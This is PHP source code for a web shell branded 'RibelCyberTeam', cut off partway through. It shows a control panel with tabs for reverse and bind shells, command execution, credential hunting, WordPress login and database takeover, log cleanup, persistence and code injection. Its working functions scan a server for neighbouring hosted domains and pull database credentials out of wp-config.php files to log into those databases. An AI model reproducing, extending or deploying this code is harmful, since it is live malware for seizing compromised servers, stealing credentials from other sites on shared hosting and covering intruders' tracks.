select{box-sizing:border-box;background-color:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 9px;border-radius:6px;font-size:12px;font-family:inherit;cursor:pointer;appearance:none;-webkit-appearance:none;-moz-appearance:none;background-image:url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='12' height='12' viewBox='0 0 24 24' fill='none' stroke='%238e99ab' stroke-width='2.5' stroke-linecap='round' stroke-linejoin='round'%3E%3Cpolyline points='6 9 12 15 18 9'/%3E%3C/svg%3E");background-repeat:no-repeat;background-position:right 9px center;background-size:12px;transition:border-color .15s, box-shadow .15s;}
select:hover{border-color:#465a78;background-color:#12161f;}
select:disabled{opacity:.55;cursor:not-allowed;}
select option{background-color:#151922;color:#e6edf3;}
input[type=checkbox]{accent-color:#388bfd;cursor:pointer;}
textarea{height:auto;min-height:64px;font-family:Consolas,monospace;resize:vertical;line-height:1.45;}
table{width:100%;border-collapse:collapse;}
th,td{border:1px solid #2a3140;padding:8px;vertical-align:top;}
th{background:#1b2330;color:#fff;}
tr:hover td{background:#111723;}
a{color:#79c0ff;text-decoration:none;}
a:hover{text-decoration:underline;}
.btn{display:inline-block;background:#212936;color:#fff;border:1px solid #38465c;padding:4px 8px;font-size:11px;border-radius:5px;text-decoration:none;cursor:pointer;}
.btn:hover{background:#2a3444;text-decoration:none;}
.btn-red{background:#3a1f24;border-color:#69323b;}
.btn-green{background:#1f3527;border-color:#355d42;}
.btn-yellow{background:#3a341f;border-color:#6a5f34;}
.actions a,.actions form{display:inline;}
.small-input{width:60px !important;display:inline;}
.name{color:#e6edf3;font-weight:bold;}
.dir{color:#e6edf3;font-weight:bold;}
.file{color:#e6edf3;}
.grid td{width:33%;}
.hoverbox{position:relative;display:inline-block;}
.previewbox{display:none;position:absolute;left:160px;top:0;z-index:9999;background:#0f1117;border:1px solid #38465c;padding:6px;border-radius:8px;box-shadow:0 4px 16px rgba(0,0,0,0.45);min-width:80px;}
.previewbox img{display:block;max-width:220px;max-height:220px;border-radius:4px;}
.hoverbox:hover .previewbox{display:block;}
td{overflow:visible;}
.hoverbox{position:relative;display:inline-block;}
.previewbox{display:none;position:absolute;left:160px;top:0;z-index:9999;background:#0f1117;border:1px solid #38465c;padding:8px;border-radius:8px;box-shadow:0 4px 16px rgba(0,0,0,0.45);min-width:180px;max-width:260px;}
.previewbox img{display:block;max-width:220px;max-height:220px;border-radius:6px;margin-bottom:8px;}
.hoverbox:hover .previewbox{display:block;}
.miniinfo{font-size:11px;line-height:1.5;color:#c9d1d9;}
.miniinfo b{color:#ffffff;}
.miniinfo .row{margin-bottom:2px;}
td:first-child{white-space:normal;}
td, table, .box{overflow:visible;}
table, .box{overflow:visible;}
pre{white-space:pre-wrap;word-wrap:break-word;overflow:auto;}
.cmd-row{display:flex;gap:10px;margin-top:10px;}
.cmd-row input{flex:1;font-family:Consolas,monospace;}
.quick-cmds{display:flex;flex-wrap:wrap;gap:6px;margin-top:10px;}
.quick-cmds button{padding:3px 8px;font-size:10px;}
.tabs{display:flex;gap:8px;flex-wrap:wrap;margin-top:10px;}
.tabs .btn.active{background:#20304d;border-color:#4d70b5;color:#dce6ff;}
.tab-body{display:block;}
.out{background:#0a0e14;border:1px solid #2a3140;border-radius:6px;padding:10px;color:#7ee787;font-family:Consolas,monospace;font-size:11px;max-height:280px;overflow:auto;margin-top:10px;white-space:pre-wrap;}
.form-grid{display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-top:10px;}
.form-grid .full{grid-column:1 / -1;}
.form-grid select, .form-grid input[type=text]{margin-bottom:6px;}
.shell-list{display:grid;gap:6px;}
.hint{font-size:11px;color:#8e99ab;margin-top:4px;}
.gs-cmd-row{display:flex;gap:6px;margin-top:6px;}
.gs-cmd-row input{font-family:Consolas,monospace;font-size:11px;}
.btn-blue{background:#1f2d40;border-color:#3a4f6e;}
</style>
</head>
<body class="login-page">
<div class="top">
    <div class="title">root@RibelCyberTeam:~#</div>
    <div class="muted" style="margin-top:6px;">
        Server: <b><?php echo h($server_name); ?></b> | Host: <?php echo h($hostname); ?> |
        IP Srv: <?php echo h($ip_server); ?> | IP You: <?php echo h($ip_remote); ?><br>
        OS: <?php echo h($uname); ?><br>
        PHP: <?php echo h(phpversion()); ?> | User: <?php echo h($self_user); ?> | Software: <?php echo h($server_software); ?><br>
        DocRoot: <?php echo h($doc_root); ?><br>
        Uptime: <span id="stat-uptime"><?php echo h($uptime_h); ?></span> | CPU: <?php echo h($cores); ?> core | Load: <span id="stat-load">-</span><br>
        RAM: <span style="color:#7ee787;" id="stat-ram"><?php echo h(format_size($mem_avail*1024)); ?></span>
            / <span id="stat-ram-total"><?php echo h(format_size($mem_total*1024)); ?></span>
            <span id="stat-ram-pct" style="color:#8e99ab;">(-)</span> free<br>
        Disk: <span style="color:#7ee787;" id="stat-disk"><?php echo h(format_size($disk_free)); ?></span>
            / <span id="stat-disk-total"><?php echo h(format_size($disk_total)); ?></span>
            <span id="stat-disk-pct" style="color:#8e99ab;">(-)</span> free<br>
        safe_mode: <span style="color:<?php echo $safe_mode ? '#ff7b72' : '#7ee787'; ?>;"><?php echo h($safe_mode || 'off'); ?></span> |
        open_basedir: <span style="color:<?php echo $open_basedir ? '#ff7b72' : '#7ee787'; ?>;"><?php echo h($open_basedir || 'off'); ?></span><br>
        TimeZone: <?php echo h($timezone); ?><br>
        Disabled: <span style="color:<?php echo ($disabled === 'none' || $disabled === '') ? '#7ee787' : '#ff7b72'; ?>; word-wrap:break-word;"><?php echo h($disabled === '' ? 'none' : $disabled); ?></span><br>
        Path: <span class="path"><?php echo breadcrumb_path($cwd_real); ?></span>
        <a href="?"><strong>[ HOME ]</strong></a> ~|~
        <a href="?logout=1" style="color:#ff7b72;"><strong>[ Logout ]</strong></a>
    </div>
</div>
<div class="wrap">
<?php if ($msg != '') { ?>
<div class="msg"><?php echo $msg; ?></div>
<?php } ?>
<?php if (isset($sh_msg) && $sh_msg != '') { ?>
<div class="msg"><?php echo h($sh_msg); ?></div>
<?php } ?>
<div class="box">
    <div class="tabs">
        <a class="btn <?php echo $tab === 'shell' ? 'active' : ''; ?>" href="?<?php echo $tab === 'shell' ? '' : 'tab=shell&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'shell' ? '&#9662;' : '&#9656;'; ?> Shell - Reverse / Bind</a>
        <a class="btn <?php echo $tab === 'gs' ? 'active' : ''; ?>" href="?<?php echo $tab === 'gs' ? '' : 'tab=gs&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'gs' ? '&#9662;' : '&#9656;'; ?> GSocket</a>
        <a class="btn <?php echo $tab === 'cmd' ? 'active' : ''; ?>" href="?<?php echo $tab === 'cmd' ? '' : 'tab=cmd&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'cmd' ? '&#9662;' : '&#9656;'; ?> Command Execution</a>
        <a class="btn <?php echo $tab === 'putty' ? 'active' : ''; ?>" href="?<?php echo $tab === 'putty' ? '' : 'tab=putty&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'putty' ? '&#9662;' : '&#9656;'; ?> PuTTY Terminal</a>
        <a class="btn <?php echo $tab === 'info' ? 'active' : ''; ?>" href="?<?php echo $tab === 'info' ? '' : 'tab=info&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'info' ? '&#9662;' : '&#9656;'; ?> Info</a>
        <a class="btn <?php echo $tab === 'upurl' ? 'active' : ''; ?>" href="?<?php echo $tab === 'upurl' ? '' : 'tab=upurl&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'upurl' ? '&#9662;' : '&#9656;'; ?> Upload URL</a>
        <a class="btn <?php echo $tab === 'domain' ? 'active' : ''; ?>" href="?<?php echo $tab === 'domain' ? '' : 'tab=domain&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'domain' ? '&#9662;' : '&#9656;'; ?> Domain Detect</a>
        <a class="btn <?php echo $tab === 'hunt' ? 'active' : ''; ?>" href="?<?php echo $tab === 'hunt' ? '' : 'tab=hunt&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'hunt' ? '&#9662;' : '&#9656;'; ?> Search &amp; Hunt</a>
        <a class="btn <?php echo $tab === 'logs' ? 'active' : ''; ?>" href="?<?php echo $tab === 'logs' ? '' : 'tab=logs&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'logs' ? '&#9662;' : '&#9656;'; ?> Logs &amp; Cleanup</a>
        <a class="btn <?php echo $tab === 'mail' ? 'active' : ''; ?>" href="?<?php echo $tab === 'mail' ? '' : 'tab=mail&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'mail' ? '&#9662;' : '&#9656;'; ?> Mailer</a>
        <a class="btn <?php echo $tab === 'inject' ? 'active' : ''; ?>" href="?<?php echo $tab === 'inject' ? '' : 'tab=inject&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'inject' ? '&#9662;' : '&#9656;'; ?> Inject</a>
        <a class="btn <?php echo $tab === 'wpplugins' ? 'active' : ''; ?>" href="?<?php echo $tab === 'wpplugins' ? '' : 'tab=wpplugins&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'wpplugins' ? '&#9662;' : '&#9656;'; ?> WP Plugins</a>
        <a class="btn <?php echo $tab === 'wplogin' ? 'active' : ''; ?>" href="?<?php echo $tab === 'wplogin' ? '' : 'tab=wplogin&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'wplogin' ? '&#9662;' : '&#9656;'; ?> WP Login</a>
        <a class="btn <?php echo $tab === 'wpud' ? 'active' : ''; ?>" href="?<?php echo $tab === 'wpud' ? '' : 'tab=wpud&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'wpud' ? '&#9662;' : '&#9656;'; ?> WP Users/DB</a>
        <a class="btn <?php echo $tab === 'util' ? 'active' : ''; ?>" href="?<?php echo $tab === 'util' ? '' : 'tab=util&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'util' ? '&#9662;' : '&#9656;'; ?> Encode/Decode</a>
        <a class="btn <?php echo $tab === 'cred' ? 'active' : ''; ?>" href="?<?php echo $tab === 'cred' ? '' : 'tab=cred&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'cred' ? '&#9662;' : '&#9656;'; ?> Cred Hunter</a>
        <a class="btn <?php echo $tab === 'dbcli' ? 'active' : ''; ?>" href="?<?php echo $tab === 'dbcli' ? '' : 'tab=dbcli&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab === 'dbcli' ? '&#9662;' : '&#9656;'; ?> DB Client</a>
        <a class="btn <?php echo $tab_ext === 'process' ? 'active' : ''; ?>" href="?<?php echo $tab_ext === 'process' ? '' : 'tab=process&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab_ext === 'process' ? '&#9662;' : '&#9656;'; ?> Processes</a>
        <a class="btn <?php echo $tab_ext === 'cron' ? 'active' : ''; ?>" href="?<?php echo $tab_ext === 'cron' ? '' : 'tab=cron&'; ?>path=<?php echo urlencode($cwd_real); ?>"><?php echo $tab_ext === 'cron' ? '&#9662;' : '&#9656;'; ?> Persistence</a>
    </div>
</div>
<?php
$action_page = isset($_GET['action_page']) ? $_GET['action_page'] : '';
$target_file = isset($_GET['target']) ? $_GET['target'] : '';
$fm_show_quick = ($tab === '' && $tab_ext === '') && !($view != '' && @is_file($view)) && !($edit != '' && @is_file($edit)) && !($action_page != '' && $target_file != '' && @file_exists($target_file));
?>
<?php if ($fm_show_quick): ?>
<div class="box">
    <table class="grid">
        <tr>
            <td>
                <div class="name">New File</div>
                <form method="post" style="margin-top:10px;">
                    <input type="hidden" name="action" value="new_file">
                    <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
                    <input type="text" name="name" placeholder="nama file baru">
                    <div style="margin-top:10px;"><input type="submit" class="btn btn-green" value="Create"></div>
                </form>
            </td>
             <td>
                <div class="name">New Folder</div>
                <form method="post" style="margin-top:10px;">
                    <input type="hidden" name="action" value="new_folder">
                    <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
                    <input type="text" name="name" placeholder="nama folder baru">
                    <div style="margin-top:10px;"><input type="submit" class="btn btn-green" value="Create"></div>
                </form>
             </td>
             <td>
                <div class="name">Upload File</div>
                <form method="post" enctype="multipart/form-data" style="margin-top:10px;">
                    <input type="hidden" name="action" value="upload">
                    <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
                    <input type="file" name="upfile">
                    <div style="margin-top:10px;"><input type="submit" class="btn btn-green" value="Upload"></div>
                </form>
             </td>
         </tr>
     </table>
</div>
<?php endif; ?>
<?php
$WID_SCAN_ROOTS = '';

function wid_nslash($p) { return str_replace('\\', '/', (string)$p); }
function wid_domain_like($name) { return (bool)preg_match('/^(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z]{2,63}$/i', (string)$name); }
function wid_normalize_root($root) {
    $root = trim((string)$root); $root = trim($root, "\"'");
    if ($root === '') return '';
    if (strpos($root, '${') !== false) return '';
    $rp = @realpath($root);
    if ($rp === false || !@is_dir($rp)) return '';
    return $rp;
}
function wid_web_docroot_markers() {
    static $m = null;
    if ($m === null) $m = array('public_html','private_html','httpdocs','httpsdocs','htdocs','wwwroot','webroot','www','html','web');
    return $m;
}
function wid_account_bucket_names() {
    static $b = null;
    if ($b === null) $b = array('domains','web','sites','vhosts','subsites','httpdocs','httpsdocs');
    return $b;
}
function wid_domain_skip_home() {
    static $s = null;
    if ($s === null) $s = array('domains'=>1,'web'=>1,'sites'=>1,'vhosts'=>1,'subsites'=>1,'clients'=>1,'mail'=>1,'ssl'=>1,'tmp'=>1,'temp'=>1,'logs'=>1,'log'=>1,'cache'=>1,'caches'=>1,'backup'=>1,'backups'=>1,'public_html'=>1,'private_html'=>1,'httpdocs'=>1,'httpsdocs'=>1,'htdocs'=>1,'www'=>1,'html'=>1,'etc'=>1,'perl5'=>1,'bin'=>1,'php'=>1,'node_modules'=>1,'vendor'=>1,'sessions'=>1,'lscache'=>1);
    return $s;
}
function wid_domain_skip_nested() {
    static $s = null;
    if ($s === null) $s = array('files'=>1,'plugins'=>1,'public'=>1,'assets'=>1,'vendor'=>1,'node_modules'=>1,'cache'=>1,'caches'=>1,'tmp'=>1,'temp'=>1,'logs'=>1,'log'=>1,'mail'=>1,'ssl'=>1,'backup'=>1,'backups'=>1,'wp-admin'=>1,'wp-content'=>1,'wp-includes'=>1,'cgi-bin'=>1,'includes'=>1,'admin'=>1,'api'=>1,'cron'=>1);
    return $s;
}
function wid_hosting_docroot_domain($path) {
    static $patterns = null;
    if ($patterns === null) {
        $m = implode('|', wid_web_docroot_markers());
        $b = 'domains|web|sites|subsites';
        $patterns = array(
            '#/(?:'.$b.')/([^/]+)/(?:public_html|private_html|httpdocs|httpsdocs)$#i',
            '#/(?:vhosts|var/www/vhosts)/([^/]+)/(?:'.$m.')$#i',
            '#/(?:vhosts|var/www/vhosts)/([^/]+)$#i',
            '#/(?:'.$b.')/[^/]+/public_html/([^/]+)/(?:html|public_html|htdocs|httpdocs|wwwroot|webroot|www|web)$#i',
            '#/(?:'.$b.')/[^/]+/private_html/([^/]+)/(?:html|public_html|htdocs|httpdocs|web)$#i',
            '#/home(?:\d+)?/[^/]+/([^/]+)/(?:'.$m.')$#i',
            '#/home(?:\d+)?/[^/]+/(?:'.$b.')/([^/]+)/(?:'.$m.')$#i',
            '#/var/www/[^/]+/([^/]+)/(?:'.$m.')$#i',
            '#/var/www/[^/]+/([^/]+)$#i',
            '#/var/www/html/([^/]+)/(?:'.$m.')$#i',
            '#/var/www/html/([^/]+)$#i',
            '#/(?:srv/(?:www|http)|usr/local/www)/[^/]+/([^/]+)/(?:'.$m.')$#i',
            '#/(?:srv/(?:www|http)|usr/local/www)/[^/]+/([^/]+)$#i',
            '#/htdocs/[^/]+/([^/]+)/(?:'.$m.')$#i',
            '#/htdocs/[^/]+/([^/]+)$#i',
            '#/customers/[^/]+/([^/]+)/(?:'.$m.')$#i',
            '#/customers/[^/]+/([^/]+)$#i',
        );
    }
    $p = rtrim(wid_nslash($path), '/');
    foreach ($patterns as $pattern) {
        if (preg_match($pattern, $p, $match) && wid_domain_like($match[1])) return strtolower($match[1]);
    }
    if (wid_is_account_public_html($p) && isset($_SERVER['SERVER_NAME'])) {
        $sn = strtolower(preg_replace('/:\d+$/', '', (string)$_SERVER['SERVER_NAME']));
        if (wid_domain_like($sn)) return $sn;
    }
    return '';
}
function wid_is_account_public_html($path) {
    $p = rtrim(wid_nslash($path), '/');
    return (bool)preg_match('#/(?:home(?:\d+)?|var/www|srv/(?:www|http)|usr/local/www|htdocs|customers)/[^/]+/public_html$#i', $p);
}
function wid_is_main_public_html($path) {
    $p = rtrim(wid_nslash($path), '/');
    if (preg_match('#/(?:domains|web|sites|subsites)/[^/]+/public_html$#i', $p)) return true;
    return wid_is_account_public_html($p);
}
function wid_looks_like_webroot($dir) {
    $d = rtrim((string)$dir, '/\\');
    return @is_file($d . DIRECTORY_SEPARATOR . 'index.php')
        || @is_file($d . DIRECTORY_SEPARATOR . 'index.html')
        || @is_file($d . DIRECTORY_SEPARATOR . 'index.htm')
        || @is_file($d . DIRECTORY_SEPARATOR . 'wp-config.php')
        || @is_file($d . DIRECTORY_SEPARATOR . '.htaccess')
        || @is_file($d . DIRECTORY_SEPARATOR . 'web.config');
}
function wid_guess_domain_from_path($path) {
    $parts = explode('/', rtrim(wid_nslash($path), '/'));
    for ($i = count($parts) - 1; $i >= 0; $i--) {
        if ($parts[$i] !== '' && wid_domain_like($parts[$i])) return strtolower($parts[$i]);
    }
    return '';
}
function wid_account_home_patterns() {
    static $p = null;
    if ($p === null) $p = array('#^(/home(?:\d+)?/[^/]+)#','#^(/var/www/[^/]+)#','#^(/srv/(?:www|http)/[^/]+)#','#^(/usr/local/www/[^/]+)#','#^(/htdocs/[^/]+)#','#^(/customers/[^/]+)#');
    return $p;
}
function wid_account_home_candidates_from_path($path) {
    $out = array(); $seen = array();
    $p = rtrim(wid_nslash((string)$path), '/');
    for ($i = 0; $i < 10 && $p !== '' && $p !== '/'; $i++) {
        foreach (wid_account_home_patterns() as $pattern) {
            if (preg_match($pattern, $p, $m)) {
                $cand = $m[1];
                if (!isset($seen[$cand])) { $seen[$cand] = true; $out[] = $cand; }
            }
        }
        $parent = dirname($p);
        if ($parent === $p) break;
        $p = wid_nslash($parent);
    }
    return $out;
}
function wid_add_domain_root(&$found, $path, $source, $currentRoot, $names = array()) {
    $real = @realpath($path);
    if ($real === false || !@is_dir($real)) return;
    $key = wid_nslash($real);
    if (DIRECTORY_SEPARATOR === '\\') $key = strtolower($key);
    if (isset($found[$key])) {
        if ($source === 'current') $found[$key]['current'] = 1;
        foreach ($names as $n) {
            $n = strtolower((string)$n);
            if (wid_domain_like($n) && !in_array($n, $found[$key]['names'])) array_unshift($found[$key]['names'], $n);
        }
        if (!in_array($source, $found[$key]['source'])) $found[$key]['source'][] = $source;
        return;
    }
    $names2 = array();
    foreach ($names as $n) {
        $n = strtolower((string)$n);
        if (wid_domain_like($n) && !in_array($n, $names2)) $names2[] = $n;
    }
    if (!$names2) {
        $dm = wid_hosting_docroot_domain($real);
        if (wid_domain_like($dm)) $names2[] = $dm;
    }
    if (!$names2) return;
    $found[$key] = array('path'=>$real,'names'=>$names2,'source'=>array($source),'current'=>(($currentRoot !== false) && wid_nslash($real) === wid_nslash($currentRoot)) ? 1 : 0);
}
function wid_scan_domain_children(&$found, $basePath, $currentRoot, $source, $skip = array()) {
    $real = @realpath($basePath);
    if ($real === false || !@is_dir($real) || !@is_readable($real)) return;
    $names = @scandir($real);
    if ($names === false) return;
    foreach ($names as $name) {
        if ($name === '.' || $name === '..' || $name === '' || $name[0] === '.') continue;
        if ($skip && isset($skip[strtolower($name)])) continue;
        if (!wid_domain_like($name)) continue;
        $hostDir = $real . DIRECTORY_SEPARATOR . $name;
        if (!@is_dir($hostDir) || @is_link($hostDir)) continue;
        $added = false;
        foreach (wid_web_docroot_markers() as $marker) {
            $candidate = $hostDir . DIRECTORY_SEPARATOR . $marker;
            if (@is_dir($candidate) && !@is_link($candidate)) {
                wid_add_domain_root($found, $candidate, $source, $currentRoot, array($name));
                $added = true; break;
            }
        }
        if (!$added && wid_looks_like_webroot($hostDir)) {
            wid_add_domain_root($found, $hostDir, $source . '-root', $currentRoot, array($name));
        }
    }
}
function wid_scan_account_home(&$found, $scanHome, $currentRoot) {
    foreach (wid_account_bucket_names() as $bucket) {
        wid_scan_domain_children($found, $scanHome . DIRECTORY_SEPARATOR . $bucket, $currentRoot, $bucket . '-dir');
    }
    wid_scan_domain_children($found, $scanHome, $currentRoot, 'home-domain-folder', wid_domain_skip_home());
    foreach (wid_web_docroot_markers() as $marker) {
        $direct = $scanHome . DIRECTORY_SEPARATOR . $marker;
        if (!@is_dir($direct) || @is_link($direct)) continue;
        wid_add_domain_root($found, $direct, 'account-' . $marker, $currentRoot);
        if ($marker === 'public_html') {
            wid_scan_domain_children($found, $direct, $currentRoot, 'nested-subdomain', wid_domain_skip_nested());
        }
    }
}
function wid_hosting_layout_scan(&$found, $scanHome, $currentRoot) {
    $skipNames = array('node_modules'=>1,'vendor'=>1,'cache'=>1,'caches'=>1,'tmp'=>1,'temp'=>1,'logs'=>1,'log'=>1,'mail'=>1,'ssl'=>1,'backups'=>1,'backup'=>1,'sessions'=>1,'proc'=>1,'clients'=>1,'lscache'=>1);
    $queue = array(array($scanHome, 0));
    $seen = array(); $visited = 0; $maxVisited = 2000; $maxDepth = 7;
    $bfsStart = microtime(true);
    while (count($queue) && $visited < $maxVisited) {
        if (($visited % 50) === 0 && ((microtime(true) - $bfsStart) > 25 || (isset($GLOBALS['WID_SCAN_DEADLINE']) && microtime(true) > $GLOBALS['WID_SCAN_DEADLINE']))) break;
        $item = array_shift($queue); $dir = $item[0]; $depth = $item[1];
        $realDir = @realpath($dir);
        if ($realDir === false || !@is_dir($realDir) || !@is_readable($realDir)) continue;
        $seenKey = wid_nslash($realDir);
        if (DIRECTORY_SEPARATOR === '\\') $seenKey = strtolower($seenKey);
        if (isset($seen[$seenKey])) continue;
        $seen[$seenKey] = true; $visited++;
        $layoutDomain = wid_hosting_docroot_domain($realDir);
        if ($layoutDomain !== '') {
            wid_add_domain_root($found, $realDir, 'hosting-layout', $currentRoot, array($layoutDomain));
            if (wid_is_main_public_html($realDir)) wid_scan_domain_children($found, $realDir, $currentRoot, 'nested-subdomain', wid_domain_skip_nested());
            continue;
        }
        if ($depth >= $maxDepth) continue;
        $names = @scandir($realDir); if ($names === false) continue;
        foreach ($names as $name) {
            if ($name === '.' || $name === '..' || $name === '' || $name[0] === '.') continue;
            if (isset($skipNames[strtolower($name)])) continue;
            $child = $realDir . DIRECTORY_SEPARATOR . $name;
            if (@is_dir($child) && !@is_link($child)) $queue[] = array($child, $depth + 1);
        }
    }
}
function wid_conf_vhosts() {
    $out = array();
    $dirs = array('/etc/apache2/sites-enabled','/etc/apache2/sites-available','/etc/apache2/vhosts.d','/etc/httpd/conf.d','/etc/httpd/vhosts.d','/etc/httpd/sites-enabled','/etc/nginx/sites-enabled','/etc/nginx/sites-available','/etc/nginx/conf.d','/etc/lighttpd/conf-enabled','/usr/local/etc/apache24/Includes');
    $files = array();
    foreach ($dirs as $d) {
        if (!@is_dir($d)) continue;
        $e = @scandir($d); if (!is_array($e)) continue;
        foreach ($e as $f) {
            if ($f === '.' || $f === '..') continue;
            $p = $d . '/' . $f;
            if (@is_file($p) && !@is_link($p)) $files[] = $p;
            if (count($files) >= 200) break 2;
        }
    }
    foreach (array('/etc/apache2/apache2.conf','/etc/httpd/conf/httpd.conf','/etc/apache2/httpd.conf') as $p) if (@is_file($p)) $files[] = $p;
    foreach ($files as $p) wid_parse_vhost_file($p, $out);
    return $out;
}
function wid_parse_vhost_file($path, &$out) {
    $c = @file_get_contents($path);
    if (!is_string($c) || $c === '' || strlen($c) > 1048576) return;
    $lines = explode("\n", $c); $root = ''; $names = array();
    foreach ($lines as $ln) {
        $ln = trim($ln);
        if ($ln === '' || $ln[0] === '#') continue;
        if (stripos($ln, 'DocumentRoot') !== false && preg_match('/DocumentRoot\s+["\']?([^"\'#\s]+)/i', $ln, $m)) $root = $m[1];
        if (preg_match('/^\s*ServerName\s+["\']?([^"\'\s]+)/i', $ln, $m)) {
            $h = strtolower($m[1]);
            if (wid_domain_like($h) && !in_array($h, $names)) $names[] = $h;
        }
        if (preg_match('/^\s*ServerAlias\s+(.+)$/i', $ln, $m)) {
            foreach (preg_split('/\s+/', trim($m[1])) as $h) {
                $h = strtolower(trim($h, "\"' \t"));
                if (wid_domain_like($h) && !in_array($h, $names)) $names[] = $h;
            }
        }
        if (stripos($ln, 'server_name') !== false && preg_match('/^\s*server_name\s+(.+?);/i', $ln, $m)) {
            foreach (preg_split('/\s+/', trim($m[1])) as $h) {
                if (wid_domain_like($h) && !in_array($h, $names)) $names[] = $h;
            }
        }
        if (stripos($ln, 'root') !== false && preg_match('/^\s*root\s+["\']?([^"\';#]+)/i', $ln, $m)) $root = trim($m[1]);
    }
    $root = wid_normalize_root($root);
    if ($root === '' || !$names) return;
    $out[] = array('root'=>$root,'names'=>$names,'source'=>'conf');
}
function wid_wp_config_domains($roots) {
    $out = array(); $configs = array();
    $seen = array(); $visited = 0;
    $skipNames = array('node_modules'=>1,'vendor'=>1,'cache'=>1,'caches'=>1,'tmp'=>1,'temp'=>1,'logs'=>1,'log'=>1,'mail'=>1,'ssl'=>1,'backups'=>1,'backup'=>1,'lscache'=>1);
    foreach ($roots as $root) {
        if (count($configs) >= 25) break;
        $root = trim((string)$root); if ($root === '') continue;
        $queue = array(array($root, 0));
        while (count($queue)) {
            if (count($configs) >= 25) break;
            if (isset($GLOBALS['WID_SCAN_DEADLINE']) && microtime(true) > $GLOBALS['WID_SCAN_DEADLINE']) break;
            $item = array_shift($queue); $dir = $item[0]; $depth = $item[1];
            $realDir = @realpath($dir);
            if ($realDir === false || !@is_dir($realDir) || !@is_readable($realDir)) continue;
            $key = wid_nslash($realDir);
            if (DIRECTORY_SEPARATOR === '\\') $key = strtolower($key);
            if (isset($seen[$key])) continue;
            $seen[$key] = true;
            if (++$visited > 1500) break 2;
            $cfg = $realDir . DIRECTORY_SEPARATOR . 'wp-config.php';
            if (@is_file($cfg)) $configs[$cfg] = $realDir;
            if ($depth >= 4) continue;
            $names = @scandir($realDir); if ($names === false) continue;
            foreach ($names as $name) {
                if ($name === '.' || $name === '..' || $name === '' || $name[0] === '.') continue;
                if (isset($skipNames[strtolower($name)])) continue;
                $child = $realDir . DIRECTORY_SEPARATOR . $name;
                if (@is_dir($child) && !@is_link($child)) $queue[] = array($child, $depth + 1);
            }
        }
    }
    $probes = 0;
    foreach ($configs as $cfg => $docroot) {
        if ($probes >= 6) break;
        if (isset($GLOBALS['WID_SCAN_DEADLINE']) && microtime(true) > $GLOBALS['WID_SCAN_DEADLINE']) break;
        foreach (wid_wp_domains_from_config($cfg, $docroot, $probes) as $d) $out[] = array('root'=>$docroot,'names'=>array($d),'source'=>'wp');
    }
    return $out;
}
function wid_wp_domains_from_config($file, $docroot, &$probes) {
    $domains = array();
    $c = @file_get_contents($file);
    if (!is_string($c) || $c === '' || strlen($c) > 1048576) return $domains;
    $dbname = $dbuser = $dbpass = $dbhost = $prefix = '';
    if (preg_match("/DB_NAME\s*,\s*['\"]([^'\"]+)['\"]/", $c, $m)) $dbname = $m[1];
    if (preg_match("/DB_USER\s*,\s*['\"]([^'\"]+)['\"]/", $c, $m)) $dbuser = $m[1];
    if (preg_match("/DB_PASSWORD\s*,\s*['\"]([^'\"]*)['\"]/", $c, $m)) $dbpass = $m[1];
    if (preg_match("/DB_HOST\s*,\s*['\"]([^'\"]+)['\"]/", $c, $m)) $dbhost = $m[1];
    if (preg_match("/table_prefix\s*=\s*['\"]([^'\"]+)['\"]/", $c, $m)) $prefix = $m[1];
    if ($prefix === '') $prefix = 'wp_';
    if ($dbname !== '' && $dbuser !== '') {
        $probes++;
        foreach (wid_wp_db_domains($dbname, $dbuser, $dbpass, $dbhost, $prefix) as $d) if (!in_array($d, $domains)) $domains[] = $d;
    }
    if (!$domains) {
        foreach (array(basename($docroot), basename(dirname($docroot))) as $h) {
            if (wid_domain_like($h) && !in_array(strtolower($h), $domains)) $domains[] = strtolower($h);
        }
    }
    return $domains;
}
function wid_wp_db_domains($db, $u, $p, $h, $prefix) {
    static $downHosts = array();
    $domains = array();
    $h = ($h === '') ? 'localhost' : $h;
    if ($h === 'localhost') $h = '127.0.0.1';
    $hkey = strtolower($h);
    if (isset($downHosts[$hkey])) return $domains;
    $down = false;

    if (class_exists('PDO')) {
        $drivers = PDO::getAvailableDrivers();
        if (in_array('mysql', $drivers)) {
            try {
                $pdo = @new PDO(
                    'mysql:host=' . $h . ';dbname=' . $db . ';charset=utf8',
                    $u, $p,
                    array(
                        PDO::ATTR_TIMEOUT => 2,
                        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
                    )
                );
                $tbl = '';
                $st = $pdo->query('SHOW TABLES LIKE ' . $pdo->quote($prefix . 'options'));
                if ($st) { $row = $st->fetch(PDO::FETCH_NUM); if ($row) $tbl = (string)$row[0]; }
                if ($tbl === '') {
                    foreach ($pdo->query('SHOW TABLES', PDO::FETCH_NUM) as $row) {
                        $t = (string)$row[0];
                        if (preg_match('/^[A-Za-z0-9_]+options$/', $t)) { $tbl = $t; break; }
                    }
                }
                if ($tbl !== '') {
